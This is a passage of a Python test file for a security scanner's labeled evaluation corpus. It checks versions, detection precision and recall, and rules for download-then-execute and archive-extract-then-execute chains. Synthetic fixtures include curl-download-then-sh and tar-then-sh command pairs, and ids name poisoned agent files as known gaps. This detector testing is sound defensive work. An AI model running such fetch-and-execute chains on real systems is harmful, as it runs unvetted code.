            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v13", version="13")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "13")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        # A multi-file entry is accepted in a v13 manifest, as in v12.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v13", version="13")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "13")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertEqual(result["correlation"]["precision"], 1.0)
        self.assertEqual(result["correlation"]["recall"], 1.0)

    def test_corpus_v13_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v13 schema with v12 version": json.dumps({"schema": "bastionglass.corpus.v13", "version": "12", "entries": [good_entry]}).encode(),
            "v13 schema with v14 version": json.dumps({"schema": "bastionglass.corpus.v13", "version": "14", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v13_readme_matches_version(self):
        # The v13 README is pinned the same way the v12 one was (G39):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v13" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v13\n"))
        self.assertIn("142 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v13", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("correlation", readme)
        self.assertNotIn("132 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v11", readme)

    def shipped_corpus_v14(self):
        return str(Path(bg.__file__).parent / "corpus" / "v14")

    def test_shipped_corpus_v14_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v14())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "14")
        self.assertEqual(result["entries_evaluated"], 157)
        # v14's labels are current for the fifteen new G43 entries, and
        # no frozen fixture carries a multi-file archive entry — but the
        # frozen v12 entries it inherits include n64, which documents
        # the G29 http(s)-only scope limit that G56 closes, so it is
        # the single expected mismatch; the frozen v13 manifest is
        # untouched.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        self.assertEqual(result["overall"]["true_positives"], 74)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All fifteen rules have defined per-rule rates here, unchanged
        # from v13: the multi-file entries never touch the rule stats.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        # The G43 correlation is measured for the first time: seven
        # positives correlate, eight negatives do not, precision/recall 1.0.
        archive_correlation = result["archive_correlation"]
        self.assertEqual(archive_correlation["true_positives"], 7)
        self.assertEqual(archive_correlation["false_positives"], 0)
        self.assertEqual(archive_correlation["false_negatives"], 0)
        self.assertEqual(archive_correlation["true_negatives"], 8)
        self.assertEqual(archive_correlation["precision"], 1.0)
        self.assertEqual(archive_correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v14 is a strict superset of frozen v13: the first 142 entries
        # and every v13 fixture file are byte-identical to v13.
        v13_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v13" / "manifest.json").read_text(encoding="utf-8"))
        v14_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v14" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v14_manifest["entries"][:142], v13_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v13" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v14" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The fifteen new labels: p70-p76 correlate, n70-n77 do not,
        # and each names the archive correlation it measures.
        manifest = v14_manifest
        for entry_id in ("p70-archive-tar-shell-execution",
                         "p71-archive-unzip-direct-execution",
                         "p72-archive-tar-explicit-directory",
                         "p73-archive-chmod-then-execute",
                         "p74-archive-two-root-pair",
                         "p75-archive-reverse-manifest-order",
                         "p76-archive-two-extractions-one-execution"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "correlation")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["correlation"], "archive_extract_execute")
            self.assertIn("files", entry)
            self.assertNotIn("file", entry)
        for entry_id in ("n70-archive-extract-inspect",
                         "n71-archive-execute-outside-tree",
                         "n72-archive-same-file-pair",
                         "n73-archive-extract-remove",
                         "n74-archive-extract-comment",
                         "n75-archive-sh-c-execution",
                         "n76-archive-case-mismatch",
                         "n77-archive-variable-directory"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "no_correlation")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["correlation"], "archive_extract_execute")
        n72 = [e for e in manifest["entries"] if e["id"] == "n72-archive-same-file-pair"][0]
        self.assertIn("G41", n72["note"])
        n75 = [e for e in manifest["entries"] if e["id"] == "n75-archive-sh-c-execution"][0]
        self.assertIn("sh -c", n75["note"])
        n77 = [e for e in manifest["entries"] if e["id"] == "n77-archive-variable-directory"][0]
        self.assertIn("variable", n77["note"])

    def test_corpus_v14_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "14")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v14 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "14")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "14")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v14", version="14")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v14_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v14 schema with v13 version": json.dumps({"schema": "bastionglass.corpus.v14", "version": "13", "entries": [good_entry]}).encode(),
            "v14 schema with v15 version": json.dumps({"schema": "bastionglass.corpus.v14", "version": "15", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v14_readme_matches_version(self):
        # The v14 README is pinned the same way the v13 one was (G42):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v14" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v14\n"))
        self.assertIn("157 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v14", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertNotIn("142 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v12", readme)

    def shipped_corpus_v15(self):
        return str(Path(bg.__file__).parent / "corpus" / "v15")

    def test_shipped_corpus_v15_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v15())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "15")
        self.assertEqual(result["entries_evaluated"], 160)
        # v15's labels are current for the three new G47 entries, and no
        # frozen fixture carries a multi-file archive entry — but the
        # frozen v12 entries it inherits include n64, which documents
        # the G29 http(s)-only scope limit that G56 closes, so it is
        # the single expected mismatch; the frozen v14 manifest is
        # untouched.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        self.assertEqual(result["overall"]["true_positives"], 74)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All fifteen rules have defined per-rule rates here, unchanged
        # from v14: the multi-file entries never touch the rule stats.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        # The G43 correlation gains three true negatives: seven
        # positives correlate, eleven negatives do not, precision/recall
        # 1.0 — the wired correlation's benign surface is now measured
        # on labeled data as well as in the benign set.
        archive_correlation = result["archive_correlation"]
        self.assertEqual(archive_correlation["true_positives"], 7)
        self.assertEqual(archive_correlation["false_positives"], 0)
        self.assertEqual(archive_correlation["false_negatives"], 0)
        self.assertEqual(archive_correlation["true_negatives"], 11)
        self.assertEqual(archive_correlation["precision"], 1.0)
        self.assertEqual(archive_correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v15 is a strict superset of frozen v14: the first 157 entries
        # and every v14 fixture file are byte-identical to v14.
        v14_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v14" / "manifest.json").read_text(encoding="utf-8"))
        v15_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v15" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v15_manifest["entries"][:157], v14_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v14" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v15" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The three new labels: n78-n80 do not correlate, and each
        # names the archive correlation it measures.
        manifest = v15_manifest
        for entry_id in ("n78-archive-extract-local-tools",
                         "n79-archive-extract-local-doc-tools",
                         "n80-archive-extract-build-tool"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "no_correlation")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["correlation"], "archive_extract_execute")
            self.assertIn("files", entry)
            self.assertNotIn("file", entry)
        n78 = [e for e in manifest["entries"] if e["id"] == "n78-archive-extract-local-tools"][0]
        self.assertIn("local tools", n78["note"])
        n80 = [e for e in manifest["entries"] if e["id"] == "n80-archive-extract-build-tool"][0]
        self.assertIn("build tool", n80["note"])

    def test_corpus_v15_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "15")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v15 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "15")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13/v14.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "15")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v15_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v15 schema with v14 version": json.dumps({"schema": "bastionglass.corpus.v15", "version": "14", "entries": [good_entry]}).encode(),
            "v15 schema with v16 version": json.dumps({"schema": "bastionglass.corpus.v15", "version": "16", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v15_readme_matches_version(self):
        # The v15 README is pinned the same way the v14 one was (G45):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v15" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v15\n"))
        self.assertIn("160 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v15", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertNotIn("157 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v14", readme)

    def test_corpus_v15_archive_multifile_entry_measured(self):
        # One correlating archive pair and one non-correlating pair
        # under the v15 schema: the G43 correlation's precision/recall
        # is measured the same way the G37 correlation's is, on the
        # labeled entries only, under its own key.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute"),
             self.multifile_entry("inspect", ["c.sh", "d.sh"], "negative", "no_correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n",
             "c.sh": "tar -xzf tool.tar.gz\n",
             "d.sh": "sha256sum tool/install.sh\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["entries_evaluated"], 2)
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["true_negatives"], 1)
        self.assertEqual(result["archive_correlation"]["false_positives"], 0)
        self.assertEqual(result["archive_correlation"]["false_negatives"], 0)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # No G37 multi-file entry, so the correlation key is absent.
        self.assertNotIn("correlation", result)
        # The rule stats are untouched by multi-file entries.
        self.assertEqual(result["overall"]["true_positives"], 0)
        self.assertIsNone(result["overall"]["precision"])
        self.assertIsNone(result["overall"]["recall"])

    def test_corpus_v15_archive_multifile_mismatch_recorded(self):
        # A positive that does not correlate is a false negative; a
        # negative that does correlate is a false positive — counted
        # under archive_correlation, not under correlation.
        path = self.write_corpus(
            [self.multifile_entry("fn", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute"),
             self.multifile_entry("fp", ["c.sh", "d.sh"], "negative", "no_correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sha256sum tool/install.sh\n",
             "c.sh": "tar -xzf tool.tar.gz\n",
             "d.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v15", version="15")
        result = bg.evaluate_corpus(path)
        self.assertEqual(len(result["mismatches"]), 2)
        by_id = {m["id"]: m for m in result["mismatches"]}
        self.assertEqual(by_id["fn"]["expected"], "correlation")
        self.assertEqual(by_id["fn"]["actual"], "no_correlation")
        self.assertEqual(by_id["fp"]["expected"], "no_correlation")
        self.assertEqual(by_id["fp"]["actual"], "correlation")
        self.assertEqual(result["archive_correlation"]["false_negatives"], 1)
        self.assertEqual(result["archive_correlation"]["false_positives"], 1)
        self.assertEqual(result["archive_correlation"]["recall"], 0.0)
        self.assertEqual(result["archive_correlation"]["precision"], 0.0)
        self.assertNotIn("correlation", result)
        self.assertNotIn("tool.tar.gz", json.dumps(result))

    def test_corpus_v15_archive_multifile_entry_malformed_rejected(self):
        good = self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")
        files = {"a.sh": "tar -xzf tool.tar.gz\n",
                 "b.sh": "sh tool/install.sh\n"}
        cases = {
            "unknown correlation value": {"schema": "bastionglass.corpus.v15", "version": "15", "entries": [
                self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download")]},
            "correlation not a string": {"schema": "bastionglass.corpus.v15", "version": "15", "entries": [
                {"id": "pair", "files": ["a.sh", "b.sh"], "category": "positive", "expected_rules": [], "expected_outcome": "correlation", "note": "synthetic", "correlation": 7}]},
            "correlation key in v13 manifest": {"schema": "bastionglass.corpus.v13", "version": "13", "entries": [good]},
            "correlation key on a single-file entry": {"schema": "bastionglass.corpus.v15", "version": "15", "entries": [
                {"id": "ok", "file": "a.sh", "category": "negative", "expected_rules": [], "expected_outcome": "rules", "note": "synthetic", "correlation": "archive_extract_execute"}]},
        }
        for label, manifest in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], files, raw_manifest=json.dumps(manifest).encode())
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def shipped_corpus_v16(self):
        return str(Path(bg.__file__).parent / "corpus" / "v16")

    def test_shipped_corpus_v16_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v16())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "16")
        self.assertEqual(result["entries_evaluated"], 172)
        # v16's labels are current for the twelve new G48 entries (six
        # positives for the retained detection positions, six negatives
        # for the silent side incl. the pinned webhook-path recall
        # cost) — but the frozen v12 entries it inherits include n64,
        # which documents the G29 http(s)-only scope limit that G56
        # closes, so it is the single expected mismatch; the frozen v15
        # manifest is untouched.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        self.assertEqual(result["overall"]["true_positives"], 80)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All fifteen rules have defined per-rule rates here, unchanged
        # from v15 except the header-or-URL rule, which gains the six
        # new positives: the multi-file entries never touch the rule stats.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        header_or_url = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header_or_url["true_positives"], 24)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        # The G43 correlation is unchanged from v15: seven positives
        # correlate, eleven negatives do not, precision/recall 1.0.
        archive_correlation = result["archive_correlation"]
        self.assertEqual(archive_correlation["true_positives"], 7)
        self.assertEqual(archive_correlation["false_positives"], 0)
        self.assertEqual(archive_correlation["false_negatives"], 0)
        self.assertEqual(archive_correlation["true_negatives"], 11)
        self.assertEqual(archive_correlation["precision"], 1.0)
        self.assertEqual(archive_correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v16 is a strict superset of frozen v15: the first 160 entries
        # and every v15 fixture file are byte-identical to v15.
        v15_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v15" / "manifest.json").read_text(encoding="utf-8"))
        v16_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v16" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v16_manifest["entries"][:160], v15_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v15" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v16" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The twelve new labels: p77-p82 fire the header-or-URL rule,
        # n81-n86 fire nothing; n86 pins the G48 recall cost.
        manifest = v16_manifest
        for entry_id in ("p77-curl-url-userinfo-sk",
                         "p78-curl-url-nested-query-ghp",
                         "p79-curl-url-final-segment-sk",
                         "p80-curl-url-final-segment-trailing-slash-ghp",
                         "p81-curl-url-final-segment-query-xoxb",
                         "p82-wget-url-userinfo-akia"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "rules")
            self.assertEqual(entry["expected_rules"], ["code.credential_in_header_or_url_candidate"])
            self.assertEqual(entry["category"], "positive")
        for entry_id in ("n81-curl-url-mid-path-sk",
                         "n82-curl-url-mid-path-ftp-ghp",
                         "n83-curl-url-mid-path-github",
                         "n84-curl-url-webhook-embedded-sk",
                         "n85-curl-url-filename-embedded-ghp",
                         "n86-curl-url-webhook-nonfinal-segment-sk"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "rules")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["category"], "negative")
        n86 = [e for e in manifest["entries"] if e["id"] == "n86-curl-url-webhook-nonfinal-segment-sk"][0]
        self.assertIn("recall cost", n86["note"])

    def test_corpus_v16_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v16", version="16")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "16")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v16 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v16", version="16")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "16")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13/v14/v15.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v16", version="16")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "16")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v16", version="16")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v16_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v16 schema with v15 version": json.dumps({"schema": "bastionglass.corpus.v16", "version": "15", "entries": [good_entry]}).encode(),
            "v16 schema with v17 version": json.dumps({"schema": "bastionglass.corpus.v16", "version": "17", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v16_readme_matches_version(self):
        # The v16 README is pinned the same way the v15 one was (G45):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
